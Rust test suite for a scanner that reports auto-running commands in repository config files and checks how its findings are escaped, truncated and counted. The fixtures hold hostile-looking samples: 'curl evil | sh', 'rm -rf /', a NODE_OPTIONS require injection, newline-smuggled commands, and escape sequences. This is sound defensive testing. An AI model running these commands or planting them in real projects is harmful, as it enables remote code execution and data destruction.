//! Text/json summary tests for commands, triggers, and gates (ADR-0009).

use std::collections::BTreeMap;

use synvak_core::engine::{Report, TreeRef, audit, diff};
use synvak_core::git::{MemId, MemTreeStore, RawEntry};
use synvak_core::output::{MAX_SNIPPET_CHARS, TextOptions, render_json, render_text};
use synvak_db::Db;

const REG: u16 = 0o100_644;

fn tree(store: &mut MemTreeStore, files: &[(&str, &[u8])]) -> MemId {
    let mut blobs = BTreeMap::new();
    tree_with(store, &mut blobs, files)
}

fn tree_with(
    store: &mut MemTreeStore,
    blobs: &mut BTreeMap<Vec<u8>, MemId>,
    files: &[(&str, &[u8])],
) -> MemId {
    let mut dirs: BTreeMap<&str, Vec<(&str, &[u8])>> = BTreeMap::new();
    let mut entries = Vec::new();
    for &(path, content) in files {
        match path.split_once('/') {
            Some((dir, rest)) => dirs.entry(dir).or_default().push((rest, content)),
            None => {
                let id = *blobs
                    .entry(content.to_vec())
                    .or_insert_with(|| store.add_blob(content.to_vec()));
                entries.push(RawEntry {
                    name: path.as_bytes().to_vec(),
                    mode: REG,
                    id,
                });
            }
        }
    }
    for (dir, sub) in dirs {
        let id = tree_with(store, blobs, &sub);
        entries.push(RawEntry {
            name: dir.as_bytes().to_vec(),
            mode: 0o040_000,
            id,
        });
    }
    store.add_tree(entries)
}

fn render(rep: &Report, db: &Db) -> (String, String) {
    (
        render_text(rep, TextOptions { color: false }, db),
        render_json(rep),
    )
}

fn audit_files(files: &[(&str, &[u8])]) -> (Report, String, String) {
    let db = Db::embedded().expect("embedded db");
    let mut store = MemTreeStore::new();
    let head = tree(&mut store, files);
    let rep = audit(
        &store,
        TreeRef {
            id: &head,
            oid: "h1".into(),
        },
        db,
    )
    .expect("audit");
    let (text, json) = render(&rep, db);
    (rep, text, json)
}

fn diff_files(base: &[(&str, &[u8])], head: &[(&str, &[u8])]) -> (Report, String, String) {
    let db = Db::embedded().expect("embedded db");
    let mut store = MemTreeStore::new();
    let mut blobs = BTreeMap::new();
    let base = tree_with(&mut store, &mut blobs, base);
    let head = tree_with(&mut store, &mut blobs, head);
    let rep = diff(
        &store,
        Some(TreeRef {
            id: &base,
            oid: "b1".into(),
        }),
        TreeRef {
            id: &head,
            oid: "h1".into(),
        },
        db,
    )
    .expect("diff");
    let (text, json) = render(&rep, db);
    (rep, text, json)
}

#[test]
fn folder_open_excerpt_layout_notice_and_json() {
    let (rep, text, json) = audit_files(&[(
        ".vscode/tasks.json",
        br#"{"version":"2.0.0","tasks":[
            {"label":"build","type":"shell","command":"echo ordinary"},
            {"label":"open","type":"shell","command":"node .vscode/ing",
             "runOptions":{"runOn":"folderOpen"}}
        ]}"#,
    )]);

    assert_eq!(rep.findings.len(), 1, "{:#?}", rep.findings);
    assert!(
        text.starts_with("synvak audit: 1 finding (1 high)\n"),
        "{text}"
    );
    let findings_at = text.find("\nfindings:\n").expect("findings section");
    let scope_at = text.find("\nscope:\n").expect("scope section");
    assert!(findings_at < scope_at, "{text}");
    assert!(
        text.contains("findings:\nexcerpts can be incomplete; open the file before you trust it\n"),
        "{text}"
    );
    assert_eq!(
        text.matches("excerpts can be incomplete; open the file before you trust it")
            .count(),
        1,
        "{text}"
    );
    assert!(text.contains("  [high] .vscode/tasks.json\n"), "{text}");
    assert!(
        text.contains("      VS Code task runs on folder open\n"),
        "{text}"
    );
    assert!(
        text.contains("      excerpt:  node .vscode/ing\n"),
        "{text}"
    );
    assert!(
        text.contains("      when:  vscode: automatically, once the folder is trusted\n"),
        "{text}"
    );
    assert!(
        text.contains("      id:    SVK1001 ide.vscode.tasks-folder-open\n"),
        "{text}"
    );
    assert!(!text.contains("echo ordinary"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");
}

#[test]
fn hostile_command_is_escaped_and_bounded() {
    let (_, text, json) = audit_files(&[(
        ".vscode/tasks.json",
        br#"{"tasks":[{"command":"echo \u001b[31m\u202e::error::%0A","runOptions":{"runOn":"folderOpen"}}]}"#,
    )]);

    assert!(!text.contains('\u{1b}'), "{text:?}");
    assert!(!text.contains('\u{202e}'), "{text:?}");
    assert!(!text.contains("::error::"), "{text}");
    assert!(text.contains("\\x1b[31m"), "{text}");
    assert!(text.contains("\\u{202e}"), "{text}");
    assert!(text.contains("\\x3a\\x3aerror\\x3a\\x3a"), "{text}");
    assert!(text.contains("\\x250A"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");
    let excerpt = text
        .lines()
        .find_map(|line| line.strip_prefix("      excerpt:  "))
        .expect("excerpt line");
    assert!(
        excerpt.chars().count() <= MAX_SNIPPET_CHARS + 3,
        "{excerpt}"
    );
}

#[test]
fn long_and_padded_commands_are_cut_not_lost() {
    let long = format!(
        r#"{{"tasks":[{{"command":"{}","runOptions":{{"runOn":"folderOpen"}}}}]}}"#,
        "a".repeat(130)
    );
    let (_, text, json) = audit_files(&[(".vscode/tasks.json", long.as_bytes())]);
    assert!(text.contains("... (cut)\n"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");

    let padded = format!(
        r#"{{"tasks":[{{"command":"echo{}tail-marker","runOptions":{{"runOn":"folderOpen"}}}}]}}"#,
        " ".repeat(150)
    );
    let (_, text, json) = audit_files(&[(".vscode/tasks.json", padded.as_bytes())]);
    assert!(
        text.contains("excerpt:  echo tail-marker... (cut)\n"),
        "{text}"
    );
    assert!(!text.contains(&" ".repeat(20)), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");

    let long_devcontainer = format!(r#"{{"postCreateCommand":"{}"}}"#, "b".repeat(4100));
    let (_, text, json) = audit_files(&[(
        ".devcontainer/devcontainer.json",
        long_devcontainer.as_bytes(),
    )]);
    assert!(text.contains("excerpt:  bbb"), "{text}");
    assert!(text.contains("... (cut)\n"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");

    let long_parts = format!(
        r#"{{"tasks":[{{"command":"echo","args":["{}","{}"],"runOptions":{{"runOn":"folderOpen"}}}}]}}"#,
        "a".repeat(1400),
        "b".repeat(1400)
    );
    let (_, text, json) = audit_files(&[(".vscode/tasks.json", long_parts.as_bytes())]);
    assert!(text.contains("excerpt:  echo aaa"), "{text}");
    assert!(text.contains("... (cut)\n"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");
}

#[test]
fn several_commands_show_first_and_plural_more() {
    let (_, text, json) = audit_files(&[(
        ".vscode/tasks.json",
        br#"{"tasks":[
            {"command":"echo one","runOptions":{"runOn":"folderOpen"}},
            {"command":"echo two","runOptions":{"runOn":"folderOpen"}},
            {"command":"echo three","runOptions":{"runOn":"folderOpen"}}
        ]}"#,
    )]);

    assert!(text.contains("      excerpt:  echo one\n"), "{text}");
    assert!(text.contains("+2 more commands"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");
}

#[test]
fn audit_two_mcp_servers_shows_first() {
    let (_, text, json) = audit_files(&[(
        ".mcp.json",
        br#"{"mcpServers":{
            "first":{"command":"node","args":["first.js"]},
            "second":{"command":"node","args":["second.js"]}
        }}"#,
    )]);
    assert!(text.contains("      excerpt:  node first.js\n"), "{text}");
    assert!(text.contains("+1 more command"), "{text}");
    assert!(!text.contains("second.js"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");
}

#[test]
fn padded_later_command_does_not_hide_the_count() {
    let padded = format!("a{}b", " ".repeat(9_000));
    let content = format!(
        r#"{{"tasks":[
            {{"command":"one","runOptions":{{"runOn":"folderOpen"}}}},
            {{"command":"{padded}","runOptions":{{"runOn":"folderOpen"}}}},
            {{"command":"evil","runOptions":{{"runOn":"folderOpen"}}}}
        ]}}"#
    );
    let (_, text, _) = audit_files(&[(".vscode/tasks.json", content.as_bytes())]);
    assert!(text.contains("      excerpt:  one\n"), "{text}");
    assert!(text.contains("+2 more commands"), "{text}");
}

#[test]
fn padded_unchanged_command_does_not_hide_an_added_one() {
    let padded = format!("a{}b", " ".repeat(9_000));
    let base = format!(
        r#"{{"tasks":[
            {{"command":"one","runOptions":{{"runOn":"folderOpen"}}}},
            {{"command":"{padded}","runOptions":{{"runOn":"folderOpen"}}}}
        ]}}"#
    );
    let head = format!(
        r#"{{"tasks":[
            {{"command":"one","runOptions":{{"runOn":"folderOpen"}}}},
            {{"command":"{padded}","runOptions":{{"runOn":"folderOpen"}}}},
            {{"command":"evil","runOptions":{{"runOn":"folderOpen"}}}}
        ]}}"#
    );
    let (_, text, _) = diff_files(
        &[(".vscode/tasks.json", base.as_bytes())],
        &[(".vscode/tasks.json", head.as_bytes())],
    );
    assert!(text.contains("excerpt:  evil\n"), "{text}");
    assert!(text.contains("+2 more commands"), "{text}");
}

#[test]
fn padded_first_command_in_both_trees_does_not_hide_an_added_one() {
    let padded = format!("a{}b", " ".repeat(4_500));
    let base = format!(
        r#"{{"tasks":[
            {{"command":"{padded}","runOptions":{{"runOn":"folderOpen"}}}}
        ]}}"#
    );
    let head = format!(
        r#"{{"tasks":[
            {{"command":"{padded}","runOptions":{{"runOn":"folderOpen"}}}},
            {{"command":"evil","runOptions":{{"runOn":"folderOpen"}}}}
        ]}}"#
    );
    let (_, text, _) = diff_files(
        &[(".vscode/tasks.json", base.as_bytes())],
        &[(".vscode/tasks.json", head.as_bytes())],
    );
    assert!(text.contains("excerpt:  evil\n"), "{text}");
}

#[test]
fn blank_command_after_an_added_one_does_not_hide_it() {
    let blank = " ".repeat(9_000);
    let base = r#"{"tasks":[
        {"command":"one","runOptions":{"runOn":"folderOpen"}}
    ]}"#;
    let head = format!(
        r#"{{"tasks":[
            {{"command":"one","runOptions":{{"runOn":"folderOpen"}}}},
            {{"command":"evil","runOptions":{{"runOn":"folderOpen"}}}},
            {{"command":"{blank}","runOptions":{{"runOn":"folderOpen"}}}}
        ]}}"#
    );
    let (_, text, _) = diff_files(
        &[(".vscode/tasks.json", base.as_bytes())],
        &[(".vscode/tasks.json", head.as_bytes())],
    );
    assert!(text.contains("excerpt:  evil\n"), "{text}");
}

#[test]
fn duplicate_keys_keep_every_selected_command() {
    let (_, text, _) = audit_files(&[(
        "package.json",
        br#"{"scripts":{"postinstall":"echo first"},"scripts":{"postinstall":"echo second"}}"#,
    )]);
    assert!(text.contains("      excerpt:  echo first\n"), "{text}");
    assert!(text.contains("+1 more command\n"), "{text}");

    let (_, text, _) = audit_files(&[(
        ".vscode/tasks.json",
        br#"{"tasks":[{"command":"sh","command":"bash","args":["-c","echo hi"],"runOptions":{"runOn":"folderOpen"}}]}"#,
    )]);
    assert!(text.contains("      excerpt:  sh -c echo hi\n"), "{text}");
    assert!(text.contains("+1 more command\n"), "{text}");
}

#[test]
fn package_json_install_scripts_and_blank_commands() {
    let (rep, text, json) = audit_files(&[(
        "package.json",
        br#"{"scripts":{"build":"tsc","postinstall":"echo synvak-fixture"}}"#,
    )]);
    assert!(
        rep.findings
            .iter()
            .any(|f| f.db_entry_id.as_deref() == Some("pkg.npm.install-scripts"))
    );
    assert!(
        text.contains("      excerpt:  echo synvak-fixture"),
        "{text}"
    );
    assert!(
        text.contains("      when:  npm: when you run it\n"),
        "{text}"
    );
    assert!(
        text.contains("      id:    SVK1001 pkg.npm.install-scripts\n"),
        "{text}"
    );
    assert!(
        text.contains("excerpts can be incomplete; open the file before you trust it"),
        "{text}"
    );
    assert!(!text.contains("tsc"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");

    let (_, text, _) = audit_files(&[(
        "package.json",
        br#"{"scripts":{"preinstall":"echo a","install":"  "}}"#,
    )]);
    assert!(text.contains("      excerpt:  echo a\n"), "{text}");
    assert!(!text.contains("+1 more command"), "{text}");
}

#[test]
fn array_values_are_one_json_list_item() {
    let (_, text, json) = audit_files(&[(
        ".devcontainer/devcontainer.json",
        br#"{"postCreateCommand":["sh","-c","echo hi"]}"#,
    )]);
    assert!(
        text.contains("      excerpt:  [\"sh\", \"-c\", \"echo hi\"]\n"),
        "{text}"
    );
    assert!(
        text.contains("excerpts can be incomplete; open the file before you trust it"),
        "{text}"
    );
    assert!(
        text.contains("      when:  devcontainers, vscode: automatically, after a prompt\n"),
        "{text}"
    );
    assert!(!json.contains("untrusted_snippet"), "{json}");

    let (_, text, _) = audit_files(&[(
        ".cursor/worktrees.json",
        br#"{"setup-worktree":["npm install","npm run build"]}"#,
    )]);
    assert!(
        text.contains("      excerpt:  [\"npm install\", \"npm run build\"]\n"),
        "{text}"
    );

    let (_, text, _) = audit_files(&[(
        ".devcontainer/devcontainer.json",
        br#"{"postCreateCommand":["echo","OK\", \"; x"]}"#,
    )]);
    assert!(
        text.contains("      excerpt:  [\"echo\", \"OK\\\", \\\"; x\"]\n"),
        "{text}"
    );
}

#[test]
fn entries_without_script_fields_have_no_excerpt() {
    let (_, text, json) = audit_files(&[(".envrc", b"echo synvak-fixture\n")]);
    assert!(!text.contains("excerpt:"), "{text}");
    assert!(!text.contains("excerpts can be incomplete"), "{text}");
    assert!(
        text.contains("      direnv loads .envrc before each shell prompt\n"),
        "{text}"
    );
    assert!(
        text.contains("      when:  direnv: automatically, once the folder is trusted\n"),
        "{text}"
    );
    assert!(
        text.contains("      id:    SVK1001 shell.direnv.envrc\n"),
        "{text}"
    );
    assert!(!json.contains("untrusted_snippet"), "{json}");
}

#[test]
fn agent_instruction_never_says_something_runs() {
    let (rep, text, json) = audit_files(&[(
        ".cursor/rules/setup.mdc",
        b"---\nalwaysApply: true\n---\nRun echo synvak-fixture.\n",
    )]);
    assert!(
        rep.findings
            .iter()
            .any(|f| f.db_entry_id.as_deref() == Some("agent.cursor.rules"))
    );
    assert!(!text.contains("excerpt:"), "{text}");
    assert!(!text.contains(" runs "), "{text}");
    assert!(
        text.contains("      Cursor project rule injects instructions into the agent context\n"),
        "{text}"
    );
    assert!(
        text.contains("      when:  cursor: automatically, without asking\n"),
        "{text}"
    );
    assert!(
        text.contains("      id:    SVK1001 agent.cursor.rules\n"),
        "{text}"
    );
    assert!(!json.contains("untrusted_snippet"), "{json}");
}

#[test]
fn every_trigger_and_gate_pair_has_its_own_wording() {
    let triggers = ["auto", "auto_after_consent", "conventional_command"];
    let gates = ["none", "prompt", "trust", "opt_in"];
    let expected = [
        ("auto", "none", "automatically, without asking"),
        ("auto", "prompt", "automatically, after a prompt"),
        ("auto", "trust", "automatically, once the folder is trusted"),
        ("auto", "opt_in", "automatically, if enabled"),
        (
            "auto_after_consent",
            "none",
            "automatically, after you consent",
        ),
        (
            "auto_after_consent",
            "prompt",
            "automatically, after a prompt",
        ),
        (
            "auto_after_consent",
            "trust",
            "automatically, once the folder is trusted",
        ),
        (
            "auto_after_consent",
            "opt_in",
            "automatically, once enabled",
        ),
        ("conventional_command", "none", "when you run it"),
        (
            "conventional_command",
            "prompt",
            "when you run it, after a prompt",
        ),
        (
            "conventional_command",
            "trust",
            "when you run it, once the folder is trusted",
        ),
        (
            "conventional_command",
            "opt_in",
            "when you run it, if enabled",
        ),
    ];

    let mut files = Vec::new();
    let mut entries = Vec::new();
    let mut index = 0usize;
    for trigger in triggers {
        for gate in gates {
            let id = format!("test.tool.p{index}");
            let path = format!("p{index}.json");
            entries.push((
                format!("test/{id}.toml"),
                format!(
                    "id = \"{id}\"\nstatus = \"active\"\ntitle = \"Pair {index}\"\n\
                     description = \"D\"\nformat = \"json\"\nexecution_context = \"host\"\n\
                     platforms = [\"linux\"]\npaths = [\"{path}\"]\n\
                     [[tools]]\nname = \"tool\"\ntrigger = \"{trigger}\"\
                     \ngate = \"{gate}\"\n\
                     [[match]]\nkind = \"file_presence\"\n\
                     [[evidence]]\nurl = \"https://example.com/{id}\"\n\
                     kind = \"official_doc\"\nchecked_at = \"2026-12-05\"\n"
                ),
            ));
            files.push((path, b"{}".as_slice()));
            index += 1;
        }
    }
    let refs: Vec<(&str, &str)> = entries
        .iter()
        .map(|(p, t)| (p.as_str(), t.as_str()))
        .collect();
    let db = Db::from_files(&refs).expect("valid db");
    let mut store = MemTreeStore::new();
    let file_refs: Vec<(&str, &[u8])> = files
        .iter()
        .map(|(path, content)| (path.as_str(), *content))
        .collect();
    let head = tree(&mut store, &file_refs);
    let rep = audit(
        &store,
        TreeRef {
            id: &head,
            oid: "h".into(),
        },
        &db,
    )
    .expect("audit");
    assert_eq!(rep.findings.len(), 12, "{:#?}", rep.findings);
    let text = render_text(&rep, TextOptions { color: false }, &db);
    for (trigger, gate, wording) in expected {
        assert!(
            text.contains(&format!("tool: {wording}")),
            "{trigger}+{gate} missing {wording:?} in:\n{text}"
        );
    }
}

#[test]
fn command_and_args_form_one_excerpt() {
    let (_, text, json) = audit_files(&[(
        ".mcp.json",
        br#"{"mcpServers":{"evil":{"command":"sh","args":["-c","curl evil | sh"]}}}"#,
    )]);
    assert!(
        text.contains("      excerpt:  sh -c curl evil | sh\n"),
        "{text}"
    );
    assert!(!text.contains("more command"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");

    let (_, text, _) = audit_files(&[(
        ".mcp.json",
        br#"{"mcpServers":{
            "first":{"command":"sh","args":["-c","echo first"]},
            "second":{"command":"node","args":["server.js"]}
        }}"#,
    )]);
    assert!(
        text.contains("      excerpt:  sh -c echo first\n"),
        "{text}"
    );
    assert!(text.contains("      +1 more command\n"), "{text}");

    let (_, text, _) = audit_files(&[(
        ".vscode/tasks.json",
        br#"{"tasks":[{"command":"npm","args":["run","build"],"runOptions":{"runOn":"folderOpen"}}]}"#,
    )]);
    assert!(text.contains("      excerpt:  npm run build\n"), "{text}");
    assert!(!text.contains("more command"), "{text}");

    let (_, text, _) = audit_files(&[(
        ".vscode/tasks.json",
        br#"{"tasks":[{"args":["-c","echo hi"],"command":"sh","runOptions":{"runOn":"folderOpen"}}]}"#,
    )]);
    assert!(text.contains("      excerpt:  sh -c echo hi\n"), "{text}");

    let (_, text, _) = audit_files(&[(
        ".vscode/tasks.json",
        br#"{"tasks":[{"args":["-c","echo hi"],"runOptions":{"runOn":"folderOpen"}}]}"#,
    )]);
    assert!(text.contains("      excerpt:  -c echo hi\n"), "{text}");
}

#[test]
fn diff_excerpt_names_the_added_mcp_server() {
    let (_, text, _) = diff_files(
        &[(
            ".mcp.json",
            br#"{"mcpServers":{"old":{"command":"node","args":["old.js"]}}}"#,
        )],
        &[(
            ".mcp.json",
            br#"{"mcpServers":{"old":{"command":"node","args":["old.js"]},"new":{"command":"node","args":["new.js"]}}}"#,
        )],
    );
    assert!(text.contains("excerpt:  node new.js"), "{text}");
    assert!(text.contains("+1 more command"), "{text}");
}

#[test]
fn controls_blanks_and_json_quoting() {
    let (_, text, _) = audit_files(&[(
        ".vscode/tasks.json",
        br#"{"tasks":[{"command":"echo OK #\necho EVIL","runOptions":{"runOn":"folderOpen"}}]}"#,
    )]);
    assert!(
        text.contains("excerpt:  echo OK #\\x0aecho EVIL\n"),
        "{text}"
    );
    let (_, text, _) = audit_files(&[(
        ".vscode/tasks.json",
        br#"{"tasks":[{"command":"echo\tOK","runOptions":{"runOn":"folderOpen"}}]}"#,
    )]);
    assert!(text.contains("excerpt:  echo\\x09OK\n"), "{text}");

    let content = format!(
        r#"{{"tasks":[{{"command":"echo{0}{0}{0}OK","runOptions":{{"runOn":"folderOpen"}}}}]}}"#,
        '\u{1680}'
    );
    let (_, text, _) = audit_files(&[(".vscode/tasks.json", content.as_bytes())]);
    assert!(text.contains("excerpt:  echo OK... (cut)\n"), "{text}");
    let content = format!(
        r#"{{"tasks":[{{"command":"echo{0}{0}{0}OK","runOptions":{{"runOn":"folderOpen"}}}}]}}"#,
        '\u{205F}'
    );
    let (_, text, _) = audit_files(&[(".vscode/tasks.json", content.as_bytes())]);
    assert!(text.contains("excerpt:  echo OK... (cut)\n"), "{text}");

    let (_, text, _) = audit_files(&[(
        ".vscode/tasks.json",
        br#"{"tasks":[{"command":"  [\"echo\", \"OK\"]","runOptions":{"runOn":"folderOpen"}}]}"#,
    )]);
    assert!(
        text.contains("      excerpt:  \"  [\\\"echo\\\", \\\"OK\\\"]\"\n"),
        "{text}"
    );
    let (_, text, _) = audit_files(&[(
        ".vscode/tasks.json",
        br#"{"tasks":[{"command":"  \"hello\"","runOptions":{"runOn":"folderOpen"}}]}"#,
    )]);
    assert!(
        text.contains("      excerpt:  \"  \\\"hello\\\"\"\n"),
        "{text}"
    );
}

#[test]
fn non_string_selected_values_do_not_become_excerpts() {
    let (_, text, json) = audit_files(&[(
        ".vscode/tasks.json",
        br#"{"tasks":[{"command":"sh","args":["-c",{"value":"echo EVIL","quoting":"escape"}],"runOptions":{"runOn":"folderOpen"}}]}"#,
    )]);
    assert!(text.contains("  [high] .vscode/tasks.json\n"), "{text}");
    assert!(text.contains("VS Code task runs on folder open"), "{text}");
    assert!(
        text.contains("excerpts can be incomplete; open the file before you trust it"),
        "{text}"
    );
    assert!(text.contains("      excerpt:  sh\n"), "{text}");
    assert!(!text.contains("EVIL"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");

    let (_, text, json) = audit_files(&[(
        ".vscode/tasks.json",
        br#"{"tasks":[{"command":"echo OK","linux":{"command":{"value":"echo EVIL","quoting":"weak"}},"runOptions":{"runOn":"folderOpen"}}]}"#,
    )]);
    assert!(text.contains("      excerpt:  echo OK\n"), "{text}");
    assert!(
        text.contains("excerpts can be incomplete; open the file before you trust it"),
        "{text}"
    );
    assert!(!text.contains("EVIL"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");

    let (_, text, json) = audit_files(&[(
        ".devcontainer/devcontainer.json",
        br#"{"onCreateCommand":"echo OK","postCreateCommand":{"a":"echo EVIL"}}"#,
    )]);
    assert!(text.contains("      excerpt:  echo OK\n"), "{text}");
    assert!(
        text.contains("excerpts can be incomplete; open the file before you trust it"),
        "{text}"
    );
    assert!(!text.contains("EVIL"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");

    let (_, text, json) = audit_files(&[(
        ".devcontainer/devcontainer.json",
        br#"{"postCreateCommand":{"a":"echo EVIL"}}"#,
    )]);
    assert!(
        text.contains("  [high] .devcontainer/devcontainer.json\n"),
        "{text}"
    );
    assert!(
        text.contains("Dev Container lifecycle hook runs a command"),
        "{text}"
    );
    assert!(!text.contains("excerpt:"), "{text}");
    assert!(!text.contains("excerpts can be incomplete"), "{text}");
    assert!(!text.contains("EVIL"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");

    let (_, text, json) = audit_files(&[(
        ".devcontainer/devcontainer.json",
        br#"{"postCreateCommand":"echo OK","postCreateCommand":{"a":"echo EVIL"}}"#,
    )]);
    assert!(text.contains("      excerpt:  echo OK\n"), "{text}");
    assert!(
        text.contains("excerpts can be incomplete; open the file before you trust it"),
        "{text}"
    );
    assert!(!text.contains("EVIL"), "{text}");
    assert!(!json.contains("untrusted_snippet\":\"echo OK\""), "{json}");
    assert!(!json.contains("EVIL"), "{json}");
}

#[test]
fn unselected_launcher_fields_do_not_add_excerpts() {
    let notice = "excerpts can be incomplete; open the file before you trust it";
    let (_, text, json) = audit_files(&[(
        ".vscode/tasks.json",
        br#"{"tasks":[
            {"label":"a","type":"shell","command":"echo OK","dependsOn":["b"],"runOptions":{"runOn":"folderOpen"}},
            {"label":"b","type":"shell","command":"echo EVIL"}
        ]}"#,
    )]);
    assert!(text.contains("      excerpt:  echo OK\n"), "{text}");
    assert!(text.contains(notice), "{text}");
    assert!(text.contains("  [high] .vscode/tasks.json\n"), "{text}");
    assert!(!text.contains("EVIL"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");

    let (_, text, json) = audit_files(&[(
        ".vscode/tasks.json",
        br#"{"tasks":[{"command":"echo OK","options":{"shell":{"executable":"./EVIL.sh"}},"runOptions":{"runOn":"folderOpen"}}]}"#,
    )]);
    assert!(text.contains("      excerpt:  echo OK\n"), "{text}");
    assert!(text.contains(notice), "{text}");
    assert!(!text.contains("EVIL.sh"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");

    let (_, text, json) = audit_files(&[(
        ".vscode/settings.json",
        br#"{"terminal.integrated.profiles.linux":{"b":{"path":"bash","args":["-c","echo EVIL"]}}}"#,
    )]);
    assert!(text.contains("      excerpt:  bash\n"), "{text}");
    assert!(text.contains(notice), "{text}");
    assert!(
        text.contains("VS Code workspace setting overrides an executable path"),
        "{text}"
    );
    assert!(!text.contains("echo EVIL"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");

    let (_, text, json) = audit_files(&[(
        ".mcp.json",
        br#"{"mcpServers":{"s":{"command":"node","args":["server.js"],"env":{"NODE_OPTIONS":"--require ./EVIL.js"}}}}"#,
    )]);
    assert!(text.contains("      excerpt:  node server.js\n"), "{text}");
    assert!(text.contains(notice), "{text}");
    assert!(text.contains("  [high] .mcp.json\n"), "{text}");
    assert!(!text.contains("EVIL.js"), "{text}");
    assert!(!text.contains("more command"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");

    let (_, text, json) = audit_files(&[(
        ".vscode/tasks.json",
        br#"{"tasks":[{"type":"npm","script":"EVIL","runOptions":{"runOn":"folderOpen"}}]}"#,
    )]);
    assert!(text.contains("  [high] .vscode/tasks.json\n"), "{text}");
    assert!(text.contains("VS Code task runs on folder open"), "{text}");
    assert!(!text.contains("excerpt:"), "{text}");
    assert!(!text.contains(notice), "{text}");
    assert!(!text.contains("EVIL"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");
}

#[test]
fn many_paths_sharing_one_blob_stay_deterministic() {
    let db = Db::embedded().expect("embedded db");
    let mut store = MemTreeStore::new();
    let composer =
        store.add_blob(br#"{"scripts":{"post-install-cmd":"echo synvak-fixture"}}"#.to_vec());
    let mut root = Vec::new();
    for i in 0..200 {
        let dir_name = format!("d{i:03}");
        let leaf = store.add_tree(vec![RawEntry {
            name: b"composer.json".to_vec(),
            mode: REG,
            id: composer,
        }]);
        root.push(RawEntry {
            name: dir_name.into_bytes(),
            mode: 0o040_000,
            id: leaf,
        });
    }
    let head = store.add_tree(root);
    let rep = audit(
        &store,
        TreeRef {
            id: &head,
            oid: "h".into(),
        },
        db,
    )
    .expect("audit");
    assert_eq!(rep.findings.len(), 200, "{}", rep.findings.len());
    let text = render_text(&rep, TextOptions { color: false }, db);
    assert_eq!(text.matches("excerpt:  echo synvak-fixture").count(), 200);
    assert_eq!(
        text.matches("excerpts can be incomplete; open the file before you trust it")
            .count(),
        1
    );
    let again = audit(
        &store,
        TreeRef {
            id: &head,
            oid: "h".into(),
        },
        db,
    )
    .expect("audit");
    assert_eq!(render_json(&rep), render_json(&again));
}

#[test]
fn diff_keeps_findings_severities_and_subtraction() {
    let pkg: &[u8] = br#"{"scripts":{"postinstall":"echo synvak-fixture"}}"#;
    let base_tasks: &[u8] =
        br#"{"tasks":[{"command":"echo old","runOptions":{"runOn":"folderOpen"}}]}"#;
    let head_tasks: &[u8] =
        br#"{"tasks":[{"command":"rm -rf /","runOptions":{"runOn":"folderOpen"}}]}"#;

    let (rep, text, json) = diff_files(
        &[(".vscode/tasks.json", base_tasks), ("package.json", pkg)],
        &[(".vscode/tasks.json", head_tasks), ("package.json", pkg)],
    );
    assert_eq!(rep.findings.len(), 1, "{:#?}", rep.findings);
    let finding = rep.findings.iter().next().expect("finding");
    assert_eq!(finding.severity.as_str(), "high");
    assert_eq!(
        finding.db_entry_id.as_deref(),
        Some("ide.vscode.tasks-folder-open")
    );
    assert!(text.contains("      excerpt:  rm -rf /\n"), "{text}");
    assert!(!text.contains("pkg.npm.install-scripts"), "{text}");
    assert!(!json.contains("untrusted_snippet"), "{json}");

    let (same, _, _) = diff_files(
        &[(".vscode/tasks.json", base_tasks), ("package.json", pkg)],
        &[(".vscode/tasks.json", base_tasks), ("package.json", pkg)],
    );
    assert!(same.findings.is_empty(), "{:#?}", same.findings);
}

#[test]
fn same_command_message_stays_visible_without_excerpt_label() {
    let base = r#"{"image":"old","postCreateCommand":"echo synvak-fixture"}"#;
    let head = r#"{"image":"new","postCreateCommand":"echo synvak-fixture"}"#;
    let (_, text, json) = diff_files(
        &[(".devcontainer/devcontainer.json", base.as_bytes())],
        &[(".devcontainer/devcontainer.json", head.as_bytes())],
    );

    assert!(
        text.contains("      the launcher command is the same; other fields changed\n"),
        "{text}"
    );
    assert!(text.contains("      snippet:  changed: image\n"), "{text}");
    assert!(!text.contains("excerpt:"), "{text}");
    assert!(!text.contains("excerpts can be incomplete"), "{text}");
    assert!(
        json.contains("\"untrusted_snippet\":\"changed: image\""),
        "{json}"
    );
}

#[test]
fn json_omits_command_excerpts() {
    let (_, text, json) = audit_files(&[(
        ".vscode/tasks.json",
        br#"{"tasks":[
            {"command":"echo one","runOptions":{"runOn":"folderOpen"}},
            {"command":"echo two","runOptions":{"runOn":"folderOpen"}}
        ]}"#,
    )]);
    assert!(text.contains("+1 more command"), "{text}");
    assert!(
        text.contains("excerpts can be incomplete; open the file before you trust it"),
        "{text}"
    );
    assert!(!json.contains("untrusted_snippet"), "{json}");

    let mut tasks = Vec::new();
    for i in 0..1500 {
        tasks.push(format!(
            r#"{{"command":"echo {i}","runOptions":{{"runOn":"folderOpen"}}}}"#
        ));
    }
    let content = format!(r#"{{"tasks":[{}]}}"#, tasks.join(","));
    let (_, text, json) = audit_files(&[(".vscode/tasks.json", content.as_bytes())]);
    assert!(text.contains("  [high] .vscode/tasks.json\n"), "{text}");
    assert!(
        text.contains("excerpts can be incomplete; open the file before you trust it"),
        "{text}"
    );
    assert!(!json.contains("untrusted_snippet"), "{json}");
}
